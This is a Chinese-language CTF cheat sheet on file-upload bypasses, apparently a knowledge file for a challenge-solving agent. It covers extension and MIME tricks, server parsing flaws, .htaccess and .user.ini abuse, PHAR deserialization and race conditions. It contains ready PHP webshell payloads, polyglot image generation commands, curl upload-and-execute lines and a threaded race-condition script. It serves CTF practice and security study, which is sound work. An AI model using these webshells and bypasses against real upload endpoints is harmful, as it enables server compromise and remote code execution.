---
title: CTF Web - 文件上传绕过与利用链
categories:
  - web
topics:
  - 文件上传
  - 解析漏洞
  - PHAR
  - .htaccess
  - 二次渲染
  - 条件竞争
signals:
  - upload
  - multipart
  - 文件上传
  - 图片马
  - .user.ini
load_when: 题目有上传点、头像/附件功能，或需要把上传文件变成 RCE/任意文件读取。
---

# CTF Web - 文件上传绕过与利用链

> **适用版本**: PHP 5.x – 8.x、Java/Tomcat、Node.js、Nginx/Apache、常见 CMS/框架
> **最后更新**: 2026-11-29
> **覆盖**: 前端/扩展名/MIME/内容检查绕过、解析漏洞、.htaccess/.user.ini、PHAR、二次渲染、条件竞争、上传点组合利用
> **参考**: PortSwigger 文件上传、HackTricks、OWASP WSTG、OnSecurity Checklist

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- `multipart/form-data` 上传接口，返回路径/URL。
- 头像、附件、导入、主题包、插件安装。
- 上传后能被访问（同域静态目录）或被包含（LFI）。

### 5 分钟检查清单

```bash
# 1. 抓包看请求
# 2. 试最基础：改 Content-Type、改扩展名、加 .txt/.jpg
# 3. 看返回：是否回显路径、是否校验内容
# 4. 探测解析：上传 .php/.phtml/.jsp 是否可访问
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 只在前端校验 | 直接改包 |
| 黑名单扩展名 | 试 `.phtml/.php5/.phar/.htaccess` |
| 检查 Content-Type | 改 `image/png` |
| 检查 magic bytes | 图片马/polyglot |
| 上传后重命名/压缩 | 二次渲染或条件竞争 |
| 返回绝对路径 | 可结合 LFI/目录穿越 |

## 核心知识点

### 1. 基础绕过顺序

1. **前端校验**：禁用 JS / 改包。
2. **Content-Type**：`image/jpeg`、`image/png`。
3. **扩展名黑名单**：`.php3/.php4/.php5/.phtml/.pht/.phar`；大小写 `.PHP`；双写 `.pphphp`；尾点/尾空格 `.php.`/`.php `；`::$DATA`（Windows NTFS）；URL 编码 `%2e`。
4. **白名单**：解析漏洞、`.htaccess`、包含日志/临时文件。
5. **内容检查**：magic bytes、`getimagesize`、二次渲染。

### 2. 解析漏洞

| 环境 | 手法 |
| --- | --- |
| Apache + PHP | `AddType`/`SetHandler` 在 `.htaccess`；`file.php.jpg` 取决于 `AddHandler` |
| Nginx + PHP-FPM | `file.jpg/x.php` 的 `cgi.fix_pathinfo=1`；`%00` 截断（旧版） |
| IIS 6 | `file.asp;.jpg`、`file.asp/` |
| IIS 7 + FastCGI | `file.jpg/.php` |
| Tomcat | `file.jsp;.jpg`、`file.jsp%00.jpg`（旧版） |
| Spring/Tomcat | 上传 `.jsp` 到可访问目录 |

### 3. .htaccess 与 .user.ini

Apache 允许 `.htaccess` 时：

```apache
AddType application/x-httpd-php .jpg
# 或
SetHandler application/x-httpd-php
```

PHP-FPM + Nginx 常用 `.user.ini`：

```ini
auto_prepend_file=/path/to/uploaded/shell.jpg
```

上传 `.user.ini` 后，同目录 PHP 文件会自动包含 payload（需等待 `user_ini.cache_ttl`，默认 300s）。

### 4. 图片马与 polyglot

```bash
# GIF 头 + PHP
printf 'GIF89a<?php system($_GET[0]); ?>' > shell.gif
# 或把 PHP 追加到真实图片
cat real.jpg shell.php > shell.jpg
```

若服务端用 GD 重新渲染，追加内容会被丢弃 → 用 **二次渲染绕过**：

- 把 payload 写进 PNG 的 IDAT/PLTE 块，渲染后仍保留。
- 或用 `exif` 字段（JPEG comment）。
- 或用 SVG（若允许，直接 XSS/XXE）。

### 5. PHAR 反序列化

PHP 的 `phar://` 会触发 PHAR 元数据反序列化，即使只做 `file_exists`/`getimagesize`：

```php
// 生成
$p = new Phar("a.phar");
$p["x"] = "<?php ...";
$p->setStub("GIF89a<?php __HALT_COMPILER(); ?>");
$p->setMetadata(new Evil());
```

上传 `a.phar`（或改名为 jpg，PHAR 只认内容），再让目标用 `phar://` 打开。

### 6. 条件竞争

上传后先校验再删除、或先保存再改名时：

- 上传 `shell.php`，同时大量请求访问它。
- 用多线程让访问赶在删除前执行。
- 常见于“上传→检查→删除”逻辑。

### 7. 其他利用面

- **文件名路径穿越**：`../../var/www/html/shell.php`。
- **覆盖配置**：上传 `.env`、`config.php`、模板文件。
- **SVG/HTML**：存储型 XSS；SVG 的 `<script>`。
- **ZIP/解压**：Zip Slip（`../`）。
- **客户端**：Electron 应用上传 → 本地文件覆盖。
- **云存储**：OSS/S3 上传后对象 ACL、`Content-Type` 注入。

## 攻击链与解题流程

### Step 1：确认校验点

抓包对比：前端限制、Content-Type、扩展名、内容、大小、路径。

### Step 2：选绕过策略

- 黑名单 → 冷门扩展/大小写/尾点。
- 白名单 → 解析漏洞/配置文件/包含。
- 内容检查 → 图片马/polyglot。
- 二次渲染 → 块级注入/EXIF。
- 先存后删 → 条件竞争。

### Step 3：拿到执行

- 直接访问上传路径。
- 结合 LFI 包含（`/upload/shell.jpg`）。
- `.user.ini` + 正常 PHP 文件。
- 覆盖模板/配置触发。

### Step 4：验证与提权

```bash
curl -F "file=@shell.php;type=image/png" http://target/upload
curl http://target/uploads/shell.php?0=id
```

## 常见变体与绕过

- **尾点绕过**：Windows 会去掉末尾 `.`/空格；UniSharp Laravel Filemanager < 2.9.1（CVE-2024-21546）即此类。
- **双扩展名**：`shell.php.jpg` 是否解析取决于 `AddHandler` 顺序。
- **`%00` 截断**：PHP < 5.3.4、Java 旧版。
- **Unicode 归一化**：`%c0%ae` 等（旧 IIS）。
- **Content-Type 白名单**：用 `image/png` 但内容是 PHP。
- **`getimagesize` 通过**：真实图片头 + 追加 payload。
- **WAF**：分块传输、multipart 边界混淆、大小写。

## 工具与脚本模板

### 生成图片马

```bash
printf 'GIF89a<?php system($_GET["c"]); ?>' > shell.gif
cat cover.jpg shell.gif > shell.jpg
```

### .user.ini

```ini
auto_prepend_file=/var/www/html/upload/shell.jpg
```

### 条件竞争

```python
import requests, threading
url = "http://target/upload.php"
def race():
    while True:
        requests.get("http://target/uploads/shell.php?c=id")
for _ in range(20):
    threading.Thread(target=race, daemon=True).start()
while True:
    requests.post(url, files={"file": ("shell.php", "<?php system($_GET['c']); ?>", "image/png")})
```

### PHAR 生成

```php
<?php
$p = new Phar("/tmp/a.phar");
$p->startBuffering();
$p["x"] = "test";
$p->setStub("GIF89a<?php __HALT_COMPILER(); ?>");
$p->setMetadata(new stdClass());
$p->stopBuffering();
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 上传成功但 404 | 目录不可访问 | 找真实存储路径/静态路由 |
| 图片马不执行 | 被重命名/二次渲染 | 改解析漏洞或块级注入 |
| `.htaccess` 无效 | `AllowOverride None` | 换 `.user.ini`/解析漏洞 |
| PHAR 不触发 | 未用 `phar://` | 找文件操作函数 |
| 条件竞争失败 | 时间窗太短 | 多线程 + 慢速上传 |
| 尾点被过滤 | 服务端 strip | 试 `%2e`/空格/`::$DATA` |

## 进阶方向

- 云存储上传策略与签名 URL。
- 反序列化链 + 上传组合。
- 客户端 Electron 自动更新投毒。
- 上传到 CI/CD 产物目录。

## 参考来源

- [PortSwigger - File uploads](https://portswigger.net/web-security/file-upload) — 访问于 2026-11-29
- [HackTricks - File upload](https://hacktricks.wiki/en/pentesting-web/file-upload/index.html) — 访问于 2026-11-29
- [OWASP WSTG - Upload of malicious files](https://wstg.owasp.org/latest/14-Business_Logic/09-Upload_of_Malicious_Files/) — 访问于 2026-11-29
- [OnSecurity 上传 checklist](https://onsecurity.io/article/file-upload-checklist/) — 访问于 2026-11-29
- [PHP 手册 - Phar](https://www.php.net/manual/en/book.phar.php) — 访问于 2026-11-29
